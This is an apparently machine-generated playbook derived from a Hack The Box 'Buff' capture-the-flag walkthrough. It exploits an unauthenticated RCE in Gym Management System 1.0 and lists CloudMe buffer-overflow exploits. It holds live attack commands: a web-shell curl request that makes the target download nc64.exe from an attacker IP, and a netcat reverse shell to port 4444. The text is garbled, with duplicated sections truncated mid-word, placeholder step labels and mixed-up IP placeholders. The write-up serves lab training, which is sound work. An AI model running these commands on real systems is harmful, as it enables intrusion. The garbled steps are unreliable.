# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ADA74F1A38D5821D`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Buff/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Buff/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon port scan 7680/tcp pando-pub 8080/tcp http web-content scan /license GNU GENERAL PUBLIC LICENSE /README.md would be interesting. gym management system By searching the exploit-db, we found: Gym Management System 1.0 - Unauthenticated Remote Code Execution https://github.com/0xConstant/Gym-Management-1.0-unauthenticated-RCE.git Then we can use this script to upload a blind shell and we can enumerate the file path or make a reverse shell. In this place, we have known it was a Windows os-system, so we need to use nc64.exe to handle our reverse shell. Then we can get a stable reverse shell for us. 3, shell as SYSTEM Let's continue to enumerate the directory of shaun. There is a useful file Tasks.bat in the C:\Users\shaun\Documents\Tasks.bat and CloudMe_1112.exe in the C:\Users\shaun\Downloads\CloudMe_1112.exe When we use search the CloudMe exploits in searchsploit I think it would b

## Concept

1, Recon port scan 7680/tcp pando-pub 8080/tcp http web-content scan /license GNU GENERAL PUBLIC LICENSE /README.md would be interesting. gym management system By searching the exploit-db, we found: Gym Management System 1.0 - Unauthenticated Remote Code Execution https://github.com/0xConstant/Gym-Management-1.0-unauthenticated-RCE.git Then we can use this script to upload a blind shell and we can enumerate the file path or make a reverse shell. In this place, we have known it was a Windows os-system, so we need to use nc64.exe to handle our reverse shell. Then we can get a stable reverse shell for us. 3, shell as SYSTEM Let's continue to enumerate the directory of shaun. There is a useful file Tasks.bat in the C:\Users\shaun\Documents\Tasks.bat and CloudMe_1112.exe in the C:\Users\shaun\Downloads\CloudMe_1112.exe When we use search the CloudMe exploits in searchsploit I think it would b

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, netcat, python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl "http://{target_ip}:8080/upload/test.php?cmd=powershell%20InvokeWebRequest%20-Uri%20http%3A%2F%2F10.10.14.65%2Fnc64.exe%20-
Outfile%20c%3A%5Cusers%5Cpublic%5Cnc.exe"

powershell InvokeWebRequest -Uri http://{target_ip}:80/nc64.exe -Outfile C:\users\public\nc.exe
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** #blind shell
curl -o \programdata\nc.exe http://{target_ip}/nc.exe
\programdata\nc.exe -e cmd {target_ip} 4444

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
netstat -ano | findstr TCP | findstr ":0"
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       944
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:5040           0.0.0.0:0              LISTENING       6476
  TCP    0.0.0.0:7680           0.0.0.0:0              LISTENING       448
  TCP    0.0.0.0:8080           0.0.0.0:0              LISTENING       4884

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** tasklist /v | findstr 4884
httpd.exe                     4884                            0        148 K Unknown         BUFF\shaun

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** type Tasks.bat
START C:/xampp/xampp_start.exe

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
searchsploit CloudMe                   
---------------------------------------------------- ---------------------------------
 Exploit Title                                      |  Path
---------------------------------------------------- ---------------------------------
CloudMe 1.11.2 - Buffer Overflow (PoC)              | windows/remote/48389.py
CloudMe 1.11.2 - Buffer Overflow (SEH_DEP_ASLR)     | windows/local/48499.txt
CloudMe 1.11.2 - Buffer Overflow ROP (DEP_ASLR)     | windows/local/48840.py
Cloudme 1.9 - Buffer Overflow (DEP) (Metasploit)    | windows_x86-64/remote/45197.rb
CloudMe Sync 1.10.9 - Buffer Overflow (SEH)(DEP Byp | windows_x86-64/local/45159.py
CloudMe Sync 1.10.9 - Stack-Based Buffer Overflow ( | windows/remote/44175.rb
CloudMe Sync 1.11.0 - Local Buffer Overflow         | windows/local/44470.py
CloudMe Sync 1.11.2 - Buffer Overflow + Egghunt     | windows/remote/46218.py
CloudMe Sync 1.11.2 Buffer Overflow - WoW64 (DEP By | windows_x86-64/remote/46250.py
CloudMe Sync < 1.11.0 - Buffer Overflow             | windows/remote/44027.py
CloudMe Sync < 1.11.0 - Buffer Overflow (SEH) (DEP  | windows_x86-64/remote/44784.py
-------------------------------------------

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Buff/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Buff/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
